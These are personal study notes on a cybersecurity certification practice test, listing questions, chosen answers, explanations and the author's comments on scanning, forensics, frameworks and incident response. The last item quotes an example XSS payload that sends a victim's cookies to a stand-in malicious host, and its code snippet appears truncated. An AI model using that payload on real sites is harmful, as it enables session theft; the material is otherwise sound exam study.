# Practice Test 1
* Which of the following scan types are useful for probing firewall rules?
  * TCP ACK
    * *TCP ACK scans can be used to determine what services are allowed through a firewall. An ACK scan sends TCP packets with only the ACK bit set. Whether ports are open or closed, the target is required to respond with an RST packet.*
* You want to conduct an SYN scan, but you don't have raw socket privileges on your workstation. Which of the following commands should you use to conduct the SYN scan from your workstation?
  * nmap -sT
    * *The nmap TCP connect scan (-sT) is used when the SYN scan (-sS) is not an option. You should use the -sT flag when you do not have raw packet privileges on your workstation or if you are scanning an IPv6 network. This flag tells nmap to establish a connection with the target machine by issuing the connect system call instead of directly using an SYN scan.*
* Despite applying a critical patch for remote code execution, a vulnerability scan still flags the servers as vulnerable. Your scan configurations are correct. What could be the cause? (ChatGPT summarized question)
  * The vulnerability assessment scan is returning a false positive
  * This critical patch did not remediate the vulnerability (missed)
    * *There are two reasonable choices presented: (1) the vulnerability assessment scan is returning a false positive, or (2) this critical patch did not remediate the vulnerability. It is impossible to know which is based on the description in the question. If the patch was installed successfully, as the question states, then it is possible that the critical patch was coded incorrectly and did not actually remediate the vulnerability.*
      * I personally don't like the answer to this question because it is not on the analyst to 
* An adversary compromises a web server in your network using a zero-day exploit and then uses it as a command and control (C2) server for further attacks. Which stage of the MITRE ATT&CK framework does the use of a C2 server illustrate?
  * Command and Control
    * *In the MITRE ATT&CK framework, Command and Control is a stage that describes how an adversary communicates with systems under their control within a target network.*
* Rory is about to conduct forensics on a virtual machine. Which of the following processes should be used to ensure that all of the data is acquired forensically?
  * Suspend the machine and copy the contents of the directory it resides in
    * *The best option is to suspend the machine and copy the directory contents as long as you ensure you protect the integrity of the files by conducting a hash on them before and after copying the files. This procedure will store the virtual machine's RAM and disk contents. Since a virtual machine stores all of its data in a single file/folder on a host's hard drive, you can copy the entire virtual hard drive by copying the file/folder from the host operating system.*
* The management at Steven’s work is concerned about rogue devices being attached to the network. Which of the following solutions would quickly provide the most accurate information that Steve could use to identify rogue devices on a wired network?
  * Router and switch-based MAC address reporting
    * *The best option is MAC address reporting from a source device like a router or a switch.*
      * I originally picked SCCM because I didn't know what it meant
* A penetration tester is conducting an assessment of a wireless network that is secure using WPA2 Enterprise encryption. Which of the following are major differences between conducting reconnaissance of a wireless network versus a wired network?
  * Encryption (missed)
  * Physical accessibility
    * *Most wireless networks utilize end-to-end encryption, whereas wired networks do not. Physical accessibility is another major difference between wireless and wired networks since wireless networks can be accessed from a distance using powerful antennas. Authentication, MAC filtering, and network access control (NAC) can be implemented equally on wired and wireless networks. Port security is only applicable to wired networks.*
* A cybersecurity analyst is analyzing an employee's workstation that is acting abnormally. The analyst runs the netstat command and reviews the following output:
```
Proto       Local Address           Foreign Address         State

TCP         0.0.0.0:53                   0.0.0.0:0                       LISTENING

TCP         0.0.0.0:135                 0.0.0.0:0                       LISTENING

TCP         0.0.0.0:445                0.0.0.0:0                        LISTENING

TCP         0.0.0.0:5357              0.0.0.0:0                        LISTENING

TCP         192.168.1.4:53            91.198.117.247:443       CLOSE_WAIT

TCP         192.168.1.4:59393     74.125.224.39:443      ESTABLISHED

TCP         192.168.1.4:59515      208.50.77.89:80         ESTABLISHED

TCP         192.168.1.4:59518      69.171.227.67:443       ESTABLISHED

TCP         192.168.1.4:59522     96.16.53.227:443        ESTABLISHED

TCP         192.168.1.4:59523     96.16.53.227:443        ESTABLISHED

TCP         192.168.1.4:53 208.   71.44.30:80                  ESTABLISHED

TCP         192.168.1.4:59538     74.125.224.98:80        ESTABLISHED

TCP         192.168.1.4:59539     74.125.224.98:80        ESTABLISHED

```
* Based on this output, which of the following entries is suspicious? (SELECT THREE)
  * TCP 192.168.1.4:53     91.198.117.247:443     CLOSE_WAIT (missed)
  * TCP     192.168.1.4:53     208.71.44.30:80     ESTABLISHED
  * TCP     0.0.0.0:53     0.0.0.0:0     LISTENING
    * *While we cannot be certain that any malicious activity is ongoing based solely on this netstat output, the three entries concerning port 53 are suspicious and should be further investigated.*
* Which of the following are valid concerns when migrating to a serverless architecture?
  * Dependency on the cloud service provider
  * Protection of endpoint security (missed) 
  * Limited disaster recovery options
    * *Serverless is a modern design pattern for service delivery. With serverless, all the architecture is hosted within a cloud, but unlike “traditional” virtual private cloud (VPC) offerings, services such as authentication, web applications, and communications aren’t developed and managed as applications running on servers located within the cloud. Instead, the applications are developed as functions and microservices, each interacting with other functions to facilitate client requests. There is a heavy dependency on the cloud service provider in a serverless architecture system since all of the back-end infrastructure's patching and management functions are done by them. An organization using such an architecture would still need to prevent compromise of the user endpoints, though the cloud service provider does not manage these. Another concern with serverless architectures is that there are limited options for disaster recovery if service provisioning fails. Patching of backend infrastructure is eliminated because the infrastructure is eliminated with serverless architectures. Once migration is complete, there are no physical servers to manage, which reduces the workload on your system administration teams.*
* To increase your security, you are determined to prevent piggybacking. What technique should you implement first?
  * Install a mantrap at the entrance
    * *A mantrap is a device that only allows a single person to enter per authentication.*
      * I didn't like this answer because it asked specifically what to do *first*. The quickest and easiest option was clearly to require all employee's to wear a badge. However, I understand that it does not necessarily prevent piggybacking like a mantrap does.
* An analyst's vulnerability scanner did not have the latest set of signatures installed. Due to this, several unpatched servers may have vulnerabilities that were undetected by their scanner. You have directed the analyst to update their vulnerability scanner with the latest signatures at least 24 hours before conducting any scans. However, the results of their scans still appear to be the same. Which of the following logical controls should you use to address this situation?
  * Create a script to automatically update the signatures every 24 hours
    * *Since the analyst appears not to be installing the latest vulnerability signatures according to your instructions, it would be best to create a script and automate the process to eliminate human error.*
* You have been asked to conduct a forensic disk image on an internal 500 GB hard drive. You connect a write blocker to the drive and begin to image it using dd to copy the contents to an external 500 GB USB hard drive. Before completing the image, the tool reports that the imaging failed. Which of the following is most likely the reason for the image failure?
  * There are bad sectors on the destination drive
    * *If you have verified that the source and the target media are both the same size, then a failure has likely occurred due to bad media on the source drive or some bad sectors on the destination drive.*
* During your annual cybersecurity awareness training in your company, the instructor states that employees should be careful about what information they post on social media. According to the instructor, if you post too much personal information on social media, such as your name, birthday, hometown, and other personal details, it is much easier for an attacker to conduct which type of attack to break your passwords?
  * Cognitive password attack
    * *A cognitive password is a form of knowledge-based authentication that requires a user to answer a question, presumably something they intrinsically know, to verify their identity.*
* After a major ransomware attack on your organization, a comprehensive review process is initiated. This review involves dissecting the incident to identify what went wrong, what went well, and what steps can be taken to prevent such an event from happening again in the future. What is the term used for this critical part of the post-incident phase?
  * Lessons learned
    * *I picked root cause analysis. The lessons learned process involves a thorough review of an incident, with the goal of improving future incident responses by identifying what was done well and what needs to be improved. Root cause analysis seeks to identify the origin of an incident, but does not involve a broad review of the incident response process with the aim of improving future responses.*
* Which of the following technologies could be used to ensure that users who log in to a network are physically in the same building as the network they are attempting to authenticate on?
  * NAC (missed)
  * GPS location
    * *Geo-IP, or geolocation and country lookup of a host-based on its IP address, would identify the country of origin of the user, but not whether they are within the building's confines. Network Access Control is used to identify an endpoint's characteristics when conducting network authentication. The GPS location of the device will provide the longitude and latitude of the user, which could be compared against the GPS coordinates of the building.*
* Which of the following authentication protocols was developed by Cisco to provide authentication, authorization, and accounting services?
  * TACACS+
    * *Idk why I picked RADIUS tbh*
* Which of the following would an adversary do during the 'exploitation phase' of the Lockheed Martin kill chain? 
  * Wait for a malicious email attachment to be opened (missed)
  * Take advantage of a software, hardware, or human vulnerability
  * Wait for a user to click on a malicious link (missed)
    * *Activities taken during the exploitation phase are conducted against the target's system.  Taking advantage of or exploiting an accessible vulnerability, waiting for a malicious email attached to be opened, or waiting for a user to click on a malicious link is all part of the exploitation phase. The installation of a web shell, backdoor, or implant is all performed during the installation phase. Selecting a backdoor implant and appropriate command and control infrastructure occurs during the weaponization phase.*
* The 2014 Heartbleed bug was a serious vulnerability in OpenSSL. Which OpenSSL version was released to fix the Heartbleed bug
  * OpenSSL 1.0.1g
    * *What a dumb question*
* What remediation strategies are the MOST effective in reducing the risk to an embedded ICS from a network-based compromise?
  * Disabling unused services (missed)
  * Segmentation
    * *Segmentation is the best method to reduce the risk to an embedded ICS system from a network-based compromise. Additionally, you could disable unused services to reduce the footprint of the embedded ICS. A NIDS would not reduce the risk of attack succeeding since it can only detect it.*
* You are conducting static analysis of an application's source code and see the following:
```
(String) page += "";
```
* Based on this code snippet, which of the following security flaws exists in this application?
  * Improper input validation
    * *Based on this code snippet, the application is not utilizing input validation. This would allow a malicious user to conduct an XSS (cross-site scripting) attack. For example, an attacker could input the following for a value of “ID”: 
`'>document.location= ‘http://www.malicious-website.com/cgi-bin/cookie.cgi? Foo='+document.cookie'`*

<!--

* 
  * 
    * **